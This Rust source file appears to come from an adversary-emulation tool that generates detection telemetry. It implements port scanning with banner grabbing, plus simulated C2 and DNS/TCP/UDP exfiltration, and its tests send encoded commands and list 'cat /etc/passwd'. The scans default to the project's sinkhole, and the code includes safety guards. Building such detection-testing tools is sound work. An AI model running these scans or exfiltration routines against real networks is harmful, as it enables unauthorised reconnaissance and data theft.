            writeln!(log_file_handle, "\nC2 communication simulation complete.").unwrap();

            // Close log file
            drop(log_file_handle);

            info!(
                "Non-application layer protocol C2 simulation complete, logs saved to {log_file}"
            );

            let (success, message) = match sent {
                0 if total > 0 => (
                    false,
                    format!(
                        "Non-application layer protocol C2: 0 of {total} commands could be sent over {proto} to {target}:{port} ({}). Logs: {log_file}",
                        last_error.as_deref().unwrap_or("no connection")
                    ),
                ),
                sent if sent < total => (
                    true,
                    format!("[PARTIAL] Non-application layer protocol C2: {sent} of {total} commands sent over {proto} to {target}:{port}. Logs: {log_file}"),
                ),
                _ => (
                    true,
                    format!("Non-application layer protocol C2 simulation completed. Protocol: {protocol}, Logs: {log_file}"),
                ),
            };
            Ok(SimulationResult {
                technique_id: technique_info.id,
                success,
                message,
                artifacts: run.finish(),
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move { remove_artifacts(artifacts) })
    }
}

// ======================================
// T1046-COMMON - Network Service Discovery (Common Ports)
// ======================================
pub struct NetworkScanCommon {}

#[async_trait]
impl AttackTechnique for NetworkScanCommon {
    fn info(&self) -> Technique {
        Technique {
            id: "T1046-COMMON".to_string(),
            name: "Network Service Discovery (Common Ports)".to_string(),
            description: "Concurrent TCP scan of ports 1-1024 plus backdoor ports (1337, 4444, 31337) with UDP probes on 53/123/161/514 and protocol-specific banner grabbing. Generates high-volume connection telemetry for XDR/EDR port-scan detection.".to_string(),
            category: "DISCOVERY".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "target_hosts".to_string(),
                    description: "Target hosts to scan (comma-separated IPs). Defaults to sinkhole.signalbench.sigre.xyz (fallback 198.135.184.22).".to_string(),
                    required: false,
                    default: None,
                },
                TechniqueParameter {
                    name: "output_file".to_string(),
                    description: "Path to save scan results".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_t1046_common.log".to_string()),
                },
            ],
            detection: "High-volume sequential TCP connection attempts and UDP probes to well-known ports generate XDR/EDR port-scan alerts.".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let technique_info = self.info();
            let scan_start = Instant::now();

            let sinkhole_ip = crate::techniques::resolve_sinkhole_ip().await;
            let target_hosts = config
                .parameters
                .get("target_hosts")
                .cloned()
                .unwrap_or_else(|| sinkhole_ip.clone());
            let is_fallback = target_hosts == crate::techniques::SINKHOLE_IP_FALLBACK;
            const DEFAULT_OUTPUT: &str = "/tmp/signalbench_t1046_common.log";
            let requested_output = param(config, "output_file");

            if dry_run {
                return Ok(SimulationResult {
                    technique_id: technique_info.id,
                    success: true,
                    message: format!(
                        "Would scan ports 1-1024 + backdoor ports on {} (concurrent, 400 ms timeout) with UDP probes on 53/123/161/514{PORT_22_NOTE}",
                        target_hosts
                    ),
                    artifacts: vec![requested_output.unwrap_or_else(|| DEFAULT_OUTPUT.to_string())],
                    cleanup_required: true,
                });
            }

            // 400 ms TCP timeout: fast enough for concurrent telemetry generation,
            // generous enough for a remote sinkhole response.
            let tcp_timeout = Duration::from_millis(400);

            let hosts: Vec<String> = target_hosts
                .split(',')
                .map(|s| s.trim().to_string())
                .collect();

            let mut port_list: Vec<u16> = (1u16..=1024).collect();
            for &p in &[1337u16, 4444, 31337] {
                if !port_list.contains(&p) {
                    port_list.push(p);
                }
            }
            let udp_ports: Vec<u16> = vec![53, 123, 161, 514];

            let mut run = RunFiles::new();
            let (output_file, mut file) = run.log(requested_output.as_deref(), DEFAULT_OUTPUT)?;

            writeln!(file, "# SignalBench Network Service Discovery - Common Ports").unwrap();
            writeln!(file, "# MITRE ATT&CK Technique: T1046-COMMON").unwrap();
            writeln!(file, "# Target hosts: {target_hosts}").unwrap();
            writeln!(
                file,
                "# TCP ports: 1-1024 + backdoor ports 1337,4444,31337 ({} total)",
                port_list.len()
            )
            .unwrap();
            writeln!(file, "# UDP ports: 53,123,161,514").unwrap();
            writeln!(file, "# Concurrency: up to 100 simultaneous TCP probes, 400 ms timeout").unwrap();
            writeln!(file, "# Scan started: {}", chrono::Local::now()).unwrap();
            writeln!(file, "# ========================================================").unwrap();

            let mut total_ports_scanned = 0u32;
            let mut total_open_ports = 0u32;
            let mut total_banners_grabbed = 0u32;
            let mut total_udp_probes = 0u32;
            let mut total_udp_responses = 0u32;

            for host in &hosts {
                writeln!(file, "\n[*] Scanning host: {host}").unwrap();
                let scanned = ports_to_scan(host, &port_list, &sinkhole_ip).await;
                if scanned.len() < port_list.len() {
                    writeln!(file, "{PORT_22_SPARED}").unwrap();
                }
                writeln!(
                    file,
                    "[*] {} TCP ports - concurrent (up to 100 at a time, 400 ms timeout)",
                    scanned.len()
                )
                .unwrap();

                // Fan out up to 100 simultaneous TCP probes.
                // buffer_unordered drives at most 100 futures concurrently; results
                // arrive out of order and are sorted by port before writing to the log.
                let semaphore = Arc::new(Semaphore::new(100));
                let mut scan_results: Vec<(u16, bool, bool, Option<String>)> =
                    stream::iter(scanned)
                        .map(|port| {
                            let h = host.clone();
                            let sem = Arc::clone(&semaphore);
                            async move {
                                let _permit = sem.acquire().await.unwrap();
                                if interrupted() {
                                    return (port, false, true, None);
                                }
                                let addr = format!("{h}:{port}");
                                match timeout(tcp_timeout, TcpStream::connect(&addr)).await {
                                    Ok(Ok(mut stream)) => {
                                        let banner = grab_banner(&mut stream, port).await;
                                        // (port, open, timed_out, banner)
                                        (port, true, false, banner)
                                    }
                                    Ok(Err(_)) => (port, false, false, None),
                                    Err(_) => (port, false, true, None),
                                }
                            }
                        })
                        .buffer_unordered(100)
                        .collect()
                        .await;
                scan_results.sort_by_key(|(p, _, _, _)| *p);

                for (port, open, timed_out, banner) in &scan_results {
                    total_ports_scanned += 1;
                    if *open {
                        total_open_ports += 1;
                        let service_name = get_service_name(*port);
                        writeln!(file, "\nPort {port:5} - OPEN - {service_name}").unwrap();
                        info!("[T1046-COMMON] Port {port} on {host} is OPEN");
                        if let Some(banner_text) = banner {
                            total_banners_grabbed += 1;
                            writeln!(file, "  Banner: {}", banner_text.trim()).unwrap();
                        } else {
                            writeln!(file, "  Banner: <no banner received>").unwrap();
                        }
                    } else if *timed_out {
                        writeln!(file, "Port {port:5} - FILTERED/TIMEOUT").unwrap();
                        debug!("[T1046-COMMON] Port {port} on {host} timed out");
                    } else {
                        writeln!(file, "Port {port:5} - CLOSED").unwrap();
                        debug!("[T1046-COMMON] Port {port} on {host} CLOSED");
                    }
                }

                writeln!(file, "\n[*] TCP scan complete for {host}").unwrap();
                writeln!(file, "\n[*] Starting UDP scan on {host}").unwrap();

                for port in &udp_ports {
                    total_udp_probes += 1;
                    let service_name = get_service_name(*port);
                    writeln!(file, "\nUDP Port {port:5} - {service_name}").unwrap();
                    match probe_udp_port(host, *port).await {
                        Ok(true) => {
                            total_udp_responses += 1;
                            writeln!(file, "  Status: RESPONSE RECEIVED (likely open)").unwrap();
                        }
                        Ok(false) => {
                            writeln!(file, "  Status: NO RESPONSE (open/filtered/closed)").unwrap();
                        }
                        Err(e) => {
                            writeln!(file, "  Status: ERROR - {e}").unwrap();
                            if is_fallback {
                                debug!("[T1046-COMMON] UDP probe error on {host}:{port}: {e}");
                            } else {
                                warn!("[T1046-COMMON] UDP probe error on {host}:{port}: {e}");
                            }
                        }
                    }
                    sleep(Duration::from_millis(50)).await;
                }

                writeln!(file, "\n[*] UDP scan complete for {host}").unwrap();
            }

            let scan_duration = scan_start.elapsed();
            let total_connections = total_ports_scanned + total_udp_probes;

            writeln!(file, "\n# ========================================================").unwrap();
            writeln!(file, "# SCAN SUMMARY").unwrap();
            writeln!(file, "# TCP ports scanned: {total_ports_scanned}").unwrap();
            writeln!(file, "# Open TCP ports: {total_open_ports}").unwrap();
            writeln!(file, "# Banners grabbed: {total_banners_grabbed}").unwrap();
            writeln!(file, "# UDP probes sent: {total_udp_probes}").unwrap();
            writeln!(file, "# UDP responses received: {total_udp_responses}").unwrap();
            writeln!(file, "# Total connections: {total_connections}").unwrap();
            writeln!(file, "# Scan duration: {:.2}s", scan_duration.as_secs_f64()).unwrap();
            writeln!(file, "# Scan completed: {}", chrono::Local::now()).unwrap();
            writeln!(file, "# ========================================================").unwrap();

            drop(file);

            let summary = format!(
                "Common port scan: {} TCP ({} open, {} banners), {} UDP ({} responses) in {:.2}s",
                total_ports_scanned,
                total_open_ports,
                total_banners_grabbed,
                total_udp_probes,
                total_udp_responses,
                scan_duration.as_secs_f64()
            );

            info!("[T1046-COMMON] {summary}");
            println!("\n[T1046-COMMON] {summary}");
            println!("[T1046-COMMON] Results saved to: {output_file}");

            Ok(SimulationResult {
                technique_id: technique_info.id,
                success: true,
                message: summary,
                artifacts: run.finish(),
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move { remove_artifacts(artifacts) })
    }
}

// ======================================
// T1046-HIGH-VALUE - Network Service Discovery (High-Value Ports)
// ======================================
pub struct NetworkScanHighValue {}

#[async_trait]
impl AttackTechnique for NetworkScanHighValue {
    fn info(&self) -> Technique {
        Technique {
            id: "T1046-HIGH-VALUE".to_string(),
            name: "Network Service Discovery (High-Value Ports)".to_string(),
            description: "Targeted TCP scan of ~100 high-value ports: databases (MySQL, PostgreSQL, MongoDB, Redis, Cassandra, Elasticsearch), container/K8s APIs (Docker, etcd, Kubelet), message queues (RabbitMQ, Kafka, MQTT), VPN endpoints (OpenVPN, IPsec, L2TP), and IoT/industrial protocols (Modbus, BACnet). Includes protocol-specific banner grabbing.".to_string(),
            category: "DISCOVERY".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "target_hosts".to_string(),
                    description: "Target hosts to scan (comma-separated IPs). Defaults to sinkhole.signalbench.sigre.xyz (fallback 198.135.184.22).".to_string(),
                    required: false,
                    default: None,
                },
                TechniqueParameter {
                    name: "output_file".to_string(),
                    description: "Path to save scan results".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_t1046_highvalue.log".to_string()),
                },
            ],
            detection: "Targeted access to database ports (3306, 5432, 27017), container APIs (2375, 10250, 6443), VPN endpoints (1194, 500), and industrial protocols (502, 47808) triggers XDR/EDR high-severity alerts.".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let technique_info = self.info();
            let scan_start = Instant::now();

            let sinkhole_ip = crate::techniques::resolve_sinkhole_ip().await;
            let target_hosts = config
                .parameters
                .get("target_hosts")
                .cloned()
                .unwrap_or_else(|| sinkhole_ip.clone());
            let tcp_timeout = if target_hosts == crate::techniques::SINKHOLE_IP_FALLBACK {
                Duration::from_secs(1)
            } else {
                Duration::from_secs(2)
            };
            const DEFAULT_OUTPUT: &str = "/tmp/signalbench_t1046_highvalue.log";
            let requested_output = param(config, "output_file");

            if dry_run {
                return Ok(SimulationResult {
                    technique_id: technique_info.id,
                    success: true,
                    message: format!(
                        "Would scan {} high-value ports on {} (databases, containers, VPN, IoT){PORT_22_NOTE}",
                        TARGETED_HIGH_VALUE_PORTS.len(),
                        target_hosts
                    ),
                    artifacts: vec![requested_output.unwrap_or_else(|| DEFAULT_OUTPUT.to_string())],
                    cleanup_required: true,
                });
            }

            let hosts: Vec<String> = target_hosts
                .split(',')
                .map(|s| s.trim().to_string())
                .collect();

            let mut run = RunFiles::new();
            let (output_file, mut file) = run.log(requested_output.as_deref(), DEFAULT_OUTPUT)?;

            writeln!(
                file,
                "# SignalBench Network Service Discovery - High-Value Ports"
            )
            .unwrap();
            writeln!(file, "# MITRE ATT&CK Technique: T1046-HIGH-VALUE").unwrap();
            writeln!(file, "# Target hosts: {target_hosts}").unwrap();
            writeln!(
                file,
                "# Ports: {} high-value targets (databases, containers, VPN, IoT)",
                TARGETED_HIGH_VALUE_PORTS.len()
            )
            .unwrap();
            writeln!(file, "# Scan started: {}", chrono::Local::now()).unwrap();
            writeln!(
                file,
                "# ========================================================"
            )
            .unwrap();

            let mut targeted_ports_scanned = 0u32;
            let mut targeted_open_ports = 0u32;
            let mut targeted_banners_grabbed = 0u32;

            info!(
                "[T1046-HIGH-VALUE] Starting targeted scan ({} ports)",
                TARGETED_HIGH_VALUE_PORTS.len()
            );
            println!(
                "[T1046-HIGH-VALUE] Scanning {} high-value ports...",
                TARGETED_HIGH_VALUE_PORTS.len()
            );

            for host in &hosts {
                writeln!(file, "\n[*] Scanning host: {host}").unwrap();
                let scanned = ports_to_scan(host, TARGETED_HIGH_VALUE_PORTS, &sinkhole_ip).await;
                if scanned.len() < TARGETED_HIGH_VALUE_PORTS.len() {
                    writeln!(file, "{PORT_22_SPARED}").unwrap();
                }

                for port in &scanned {
                    if interrupted() {
                        break;
                    }
                    targeted_ports_scanned += 1;
                    let addr = format!("{host}:{port}");
                    let service_name = get_service_name(*port);

                    debug!("[T1046-HIGH-VALUE] Scanning {addr} ({service_name})");

                    match timeout(tcp_timeout, TcpStream::connect(&addr)).await {
                        Ok(Ok(mut stream)) => {
                            targeted_open_ports += 1;
                            writeln!(
                                file,
                                "\nPort {port:5} - OPEN - {service_name} [HIGH-VALUE]"
                            )
                            .unwrap();
                            info!(
                                "[T1046-HIGH-VALUE] Port {port} on {host} is OPEN ({service_name})"
                            );
                            let banner = grab_banner(&mut stream, *port).await;
                            if let Some(banner_text) = banner {
                                targeted_banners_grabbed += 1;
                                writeln!(file, "  Banner: {}", banner_text.trim()).unwrap();
                                if *port == 6379 && banner_text.starts_with("+PONG") {
                                    writeln!(
                                        file,
                                        "  [UNAUTHENTICATED REDIS] PING accepted without auth"
                                    )
                                    .unwrap();
                                    info!(
                                        "[T1046-HIGH-VALUE] [UNAUTHENTICATED REDIS] {host}:{port} accepted PING without auth"
                                    );
                                }
                            } else {
                                writeln!(file, "  Banner: <no banner received>").unwrap();
                            }
                        }
                        Ok(Err(e)) => {
                            writeln!(
                                file,
                                "Port {port:5} - CLOSED - {service_name} - {e}"
                            )
                            .unwrap();
                            debug!("[T1046-HIGH-VALUE] Port {port} on {host} CLOSED: {e}");
                        }
                        Err(_) => {
                            writeln!(file, "Port {port:5} - FILTERED - {service_name}").unwrap();
                            debug!(
                                "[T1046-HIGH-VALUE] Port {port} on {host} FILTERED/TIMEOUT"
                            );
                        }
                    }

                    sleep(Duration::from_millis(10)).await;
                }

                writeln!(file, "\n[*] Scan complete for {host}").unwrap();
            }

            let scan_duration = scan_start.elapsed();

            writeln!(
                file,
                "\n# ========================================================"
            )
            .unwrap();
            writeln!(file, "# SCAN SUMMARY").unwrap();
            writeln!(file, "# Ports scanned: {targeted_ports_scanned}").unwrap();
            writeln!(file, "# Open ports: {targeted_open_ports}").unwrap();
            writeln!(file, "# Banners grabbed: {targeted_banners_grabbed}").unwrap();
            writeln!(
                file,
                "# Scan duration: {:.2}s",
                scan_duration.as_secs_f64()
            )
            .unwrap();
            writeln!(file, "# Scan completed: {}", chrono::Local::now()).unwrap();
            writeln!(
                file,
                "# ========================================================"
            )
            .unwrap();

            drop(file);

            let summary = format!(
                "High-value port scan: {} ports ({} open, {} banners) in {:.2}s",
                targeted_ports_scanned,
                targeted_open_ports,
                targeted_banners_grabbed,
                scan_duration.as_secs_f64()
            );

            info!("[T1046-HIGH-VALUE] {summary}");
            println!("\n[T1046-HIGH-VALUE] {summary}");
            println!("[T1046-HIGH-VALUE] Results saved to: {output_file}");

            Ok(SimulationResult {
                technique_id: technique_info.id,
                success: true,
                message: summary,
                artifacts: run.finish(),
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move { remove_artifacts(artifacts) })
    }
}

#[cfg(test)]
mod val110_tests {
    use super::*;

    #[test]
    fn dns_query_wire_format() {
        let p = build_dns_query(0x1234, "ab.t1048.x", 1).unwrap();
        assert_eq!(&p[..12], &[0x12, 0x34, 1, 0, 0, 1, 0, 0, 0, 0, 0, 0]);
        assert_eq!(&p[12..], b"\x02ab\x05t1048\x01x\x00\x00\x01\x00\x01");
        assert!(build_dns_query(1, &format!("{}.x", "a".repeat(64)), 1).is_none());
        assert!(build_dns_query(1, "a..b", 1).is_none());
    }

    #[test]
    fn exfil_labels_are_dns_safe() {
        let l = t1048_dns_label("password=hunter2/?+ secret-data-chunk");
        assert!(l.len() <= 30 && !l.is_empty());
        assert!(l.bytes().all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-' || b == b'_'), "{l}");
    }

    /// val110 PE-01 / net-02: the queries went through dig; with no dig,
    /// nothing reached the wire.  They must be real UDP datagrams.
    #[tokio::test]
    async fn dns_exfil_queries_reach_the_server_without_dig() {
        let server = std::net::UdpSocket::bind("127.0.0.1:0").unwrap();
        server.set_read_timeout(Some(std::time::Duration::from_secs(5))).unwrap();
        let addr = server.local_addr().unwrap();
        let chunks = ["alpha", "bravo", "charlie"];
        let res = send_dns_exfil_queries(
            &chunks,
            "t1048.signalbench.sigre.xyz",
            addr,
            Duration::from_millis(50),
            Duration::from_millis(1),
        )
        .await;
        assert_eq!(res.len(), 3);
        assert!(res.iter().all(|q| q.outcome.is_ok()), "{res:?}");
        let mut buf = [0u8; 512];
        for q in &res {
            let (n, _) = server.recv_from(&mut buf).unwrap();
            let label = q.qname.split('.').next().unwrap();
            assert!(n > 12 && buf[12] as usize == label.len());
            assert_eq!(&buf[13..13 + label.len()], label.as_bytes());
        }
        let (ok, msg) = exfil_outcome("dns", 0, 62, Some("Network is unreachable"));
        assert!(!ok, "0 sent must not be a success: {msg:?}");
        assert_eq!(exfil_outcome("dns", 62, 62, None), (true, None));
    }

    /// val110 net-01: no byte was ever sent; every spawn counted as sent.
    #[tokio::test]
    async fn tcp_c2_payloads_are_really_written() {
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let port = listener.local_addr().unwrap().port().to_string();
        let server = tokio::spawn(async move {
            let mut got = Vec::new();
            for _ in 0..2 {
                let (mut s, _) = listener.accept().await.unwrap();
                let mut b = Vec::new();
                s.read_to_end(&mut b).await.unwrap();
                got.push(String::from_utf8(b).unwrap());
            }
            got
        });
        let payloads = vec![BASE64.encode("whoami"), BASE64.encode("hostname")];
        let res = send_tcp_payloads("127.0.0.1", &port, &payloads, Duration::from_secs(2), None).await;
        assert!(res.iter().all(|r| r.is_ok()), "{res:?}");
        assert_eq!(server.await.unwrap(), payloads);
        // nothing listening: an honest failure, not a transmission
        let closed = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let cport = closed.local_addr().unwrap().port().to_string();
        drop(closed);
        let res = send_tcp_payloads("127.0.0.1", &cport, &payloads[..1], Duration::from_secs(2), None).await;
        assert!(res[0].is_err());
    }

    /// val110 9.3: T1095's UDP mode piped a temp file through nc (nothing
    /// left without nc) and counted every spawn as a transmission.  Each
    /// command is now one datagram sent natively, and only a datagram the
    /// kernel took counts.
    #[tokio::test]
    async fn udp_c2_payloads_are_really_sent_and_only_real_sends_count() {
        let server = UdpSocket::bind("127.0.0.1:0").await.unwrap();
        let port = server.local_addr().unwrap().port().to_string();
        let echo = tokio::spawn(async move {
            let mut got = Vec::new();
            let mut buf = [0u8; 2048];
            for _ in 0..2 {
                let (n, from) = server.recv_from(&mut buf).await.unwrap();
                got.push(String::from_utf8(buf[..n].to_vec()).unwrap());
                server.send_to(b"ack", from).await.unwrap();
            }
            got
        });
        let payloads = vec![BASE64.encode("whoami"), BASE64.encode("hostname")];
        let res = send_udp_payloads("127.0.0.1", &port, &payloads, Some(Duration::from_secs(2))).await;
        assert_eq!(echo.await.unwrap(), payloads);
        assert_eq!(res[0].as_ref().unwrap(), &(payloads[0].len(), b"ack".to_vec()));
        assert_eq!(res[1].as_ref().unwrap().0, payloads[1].len());
        // a send that cannot happen is an Err, never counted as sent
        let res = send_udp_payloads("127.0.0.1", "not-a-port", &payloads[..1], None).await;
        assert!(res[0].is_err(), "{res:?}");
    }

    /// T1095 wrote its commands to /tmp/signalbench_c2_commands.txt, read
    /// the file back and ran each line as root: another user owning that
    /// file chose the commands.  They come from the program now, and a file
    /// that is there already is refused.
    #[tokio::test]
    async fn the_c2_commands_run_are_never_read_from_a_file() {
        let temp = tempfile::tempdir().unwrap();
        let ran = temp.path().join("ran");
        let planted = temp.path().join("commands.txt");
        let content = format!("touch {}\n", ran.display());
        std::fs::write(&planted, &content).unwrap();
        let log = temp.path().join("c2.log");
        let mut config = TechniqueConfig::default();
        for (k, v) in [
            ("command_file", planted.to_str().unwrap()),
            ("log_file", log.to_str().unwrap()),
            ("target", "127.0.0.1"),
            ("port", "9"),
        ] {
            config.parameters.insert(k.to_string(), v.to_string());
        }
        let t = NonApplicationLayerProtocol {};
        let e = t.execute(&config, false).await.unwrap_err();
        assert!(e.contains("refused"), "{e}");
        assert!(!ran.exists());
        assert_eq!(std::fs::read_to_string(&planted).unwrap(), content);
        assert!(!log.exists(), "a refused run leaves nothing");
        assert!(t1095_commands().contains(&"cat /etc/passwd"));
        // and the file is never read back
        let source = include_str!("network.rs");
        assert!(!source.contains(concat!("read_to_string(&", "command_file")));
    }

    fn output(code: i32, stdout: &str, stderr: &str) -> std::io::Result<std::process::Output> {
        use std::os::unix::process::ExitStatusExt;
        Ok(std::process::Output {
            status: std::process::ExitStatus::from_raw(code << 8),
            stdout: stdout.into(),
            stderr: stderr.into(),
        })
    }

    /// A packet nobody answered was sent; one ping could not send was not.
    #[test]
    fn ping_sent_is_what_ping_says_it_transmitted() {
        let lost = "1 packets transmitted, 0 received, 100% packet loss, time 0ms";
        assert_eq!(ping_sent(&output(0, "1 packets transmitted, 1 received", "")), Ok(()));
        assert_eq!(ping_sent(&output(1, lost, "")), Ok(()));
        assert_eq!(ping_sent(&output(1, "1 packets transmitted, 0 packets received", "")), Ok(()));
        let e = ping_sent(&output(1, "", "ping: bad address 'x'")).unwrap_err();
        assert_eq!(e, "ping exit 1: ping: bad address 'x'");
        assert!(ping_sent(&Err(std::io::ErrorKind::NotFound.into())).is_err());
    }

    /// T1048 over HTTP or ICMP and T1095 over ICMP said "completed" when
    /// nothing could be sent; an unknown protocol did too.
    #[tokio::test]
    async fn a_run_that_sent_nothing_is_a_failure_in_every_mode() {
        let temp = tempfile::tempdir().unwrap();
        let closed = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = closed.local_addr().unwrap().port();
        drop(closed);
        let config = |n: usize, protocol: &str, target: &str| {
            let mut c = TechniqueConfig::default();
            for (k, v) in [
                ("protocol", protocol.to_string()),
                ("target", target.to_string()),
                ("log_file", temp.path().join(format!("log{n}")).display().to_string()),
            ] {
                c.parameters.insert(k.to_string(), v);
            }
            c
        };
        let exfil = ExfiltrationOverAlternativeProtocol {};
        let c2 = NonApplicationLayerProtocol {};
        let nowhere = "signalbench.invalid";
        let http = format!("http://127.0.0.1:{port}");
        let runs: [(&dyn AttackTechnique, &str, &str, &str); 3] = [
            (&exfil, "http", &http, "sent 0 of 14 chunks: curl exit 7"),
            (&exfil, "ICMP", nowhere, "sent 0 of 14 chunks: ping"),
            (&c2, "icmp", nowhere, "0 of 10 commands could be sent over ICMP"),
        ];
        for (n, (technique, protocol, target, said)) in runs.iter().enumerate() {
            let r = technique.execute(&config(n, protocol, target), false).await.unwrap();
            assert!(!r.success && r.message.contains(said), "{protocol}: {} {}", r.success, r.message);
            technique.cleanup(&r.artifacts).await.unwrap();
        }
        for technique in [&exfil as &dyn AttackTechnique, &c2] {
            let c = config(9, "smtp", nowhere);
            for dry_run in [true, false] {
                let e = technique.execute(&c, dry_run).await.unwrap_err();
                assert!(e.contains("Unsupported protocol 'smtp'"), "{e}");
            }
        }
        assert!(!temp.path().join("log9").exists(), "nothing was made for it");
    }

    /// T1048's data_file, named by a config, truncated whatever was there.
    #[tokio::test]
    async fn the_exfil_data_file_never_replaces_a_file() {
        let temp = tempfile::tempdir().unwrap();
        let precious = temp.path().join("db.conf");
        std::fs::write(&precious, "keep").unwrap();
        let mut config = TechniqueConfig::default();
        config.parameters.insert("data_file".into(), precious.to_string_lossy().into_owned());
        config.parameters.insert("protocol".into(), "http".into());
        let e = ExfiltrationOverAlternativeProtocol {}.execute(&config, false).await.unwrap_err();
        assert!(e.contains("refused"), "{e}");
        assert_eq!(std::fs::read_to_string(&precious).unwrap(), "keep");
    }

    /// Port 22 of the sinkhole is the real server's own SSH: the scans'
    /// default target is spared it, any other host is not.
    #[tokio::test]
    async fn a_scan_never_tries_port_22_of_the_sinkhole() {
        let ports: Vec<u16> = (20..=24).collect();
        for host in
            ["192.0.2.9", "sinkhole.signalbench.sigre.xyz", crate::techniques::SINKHOLE_IP_FALLBACK, "13.236.153.60"]
        {
            assert_eq!(ports_to_scan(host, &ports, "192.0.2.9").await, [20, 21, 23, 24], "{host}");
        }
        assert_eq!(ports_to_scan("192.0.2.7", &ports, "192.0.2.9").await, ports);
        assert_eq!(ports_to_scan("192.0.2.9", &[80], "192.0.2.9").await, [80]);
        // which their dry runs say
        let scans: [&dyn AttackTechnique; 3] = [&NetworkServiceDiscovery {}, &NetworkScanCommon {}, &NetworkScanHighValue {}];
        for scan in scans {
            let r = scan.execute(&TechniqueConfig::default(), true).await.unwrap();
            assert!(r.message.contains("port 22 of the sinkhole is left out"), "{}", r.message);
        }
        // and each scan's ports come from it
        let source = include_str!("network.rs").split("#[cfg(test)]").next().unwrap();
        assert_eq!(source.matches("ports_to_scan(host, ").count(), 4);
        for loose in ["for port in &port_list", "for port in TARGETED_HIGH_VALUE_PORTS", "iter(port_list"] {
            assert!(!source.contains(loose), "{loose}");
        }
    }

}
